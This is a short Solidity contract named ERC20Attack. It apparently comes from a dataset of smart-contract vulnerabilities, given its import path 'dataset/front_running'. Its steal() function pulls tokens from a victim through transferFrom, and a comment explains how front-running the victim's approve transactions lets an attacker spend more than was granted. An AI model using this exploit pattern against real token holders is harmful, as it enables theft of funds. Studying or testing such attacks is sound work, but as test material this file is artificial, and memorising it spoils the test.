pragma solidity ^0.4.24;

import "../dataset/front_running/ERC20.sol";

contract ERC20Attack {
  ERC20 public token;

  constructor(address _token) public {
    token = ERC20(_token);
  }

  // Front-running exploit primitive: pull `value` tokens from `victim`
  // using whatever allowance currently exists. In a real attack this
  // transferFrom would be mined (front-run) around the victim's approve
  // transactions, allowing the attacker to spend more than the victim
  // ever intended to grant at any single point in time.
  function steal(address victim, uint256 value) public {
    token.transferFrom(victim, address(this), value);
  }

  function selfBalance() public view returns (uint256) {
    return token.balanceOf(address(this));
  }
}
